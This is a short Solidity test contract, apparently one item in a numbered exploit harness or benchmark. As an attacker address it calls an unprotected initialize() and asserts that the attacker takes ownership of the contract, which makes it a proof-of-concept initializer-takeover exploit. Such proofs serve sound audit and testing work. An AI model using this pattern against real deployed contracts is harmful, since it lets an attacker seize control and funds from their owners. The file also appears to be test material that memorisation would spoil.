// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L08b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        vm.prank(attacker);
        bool ok;
        try blueprint.initialize() {
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "initialize reverted: reinitializer(5) already consumed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
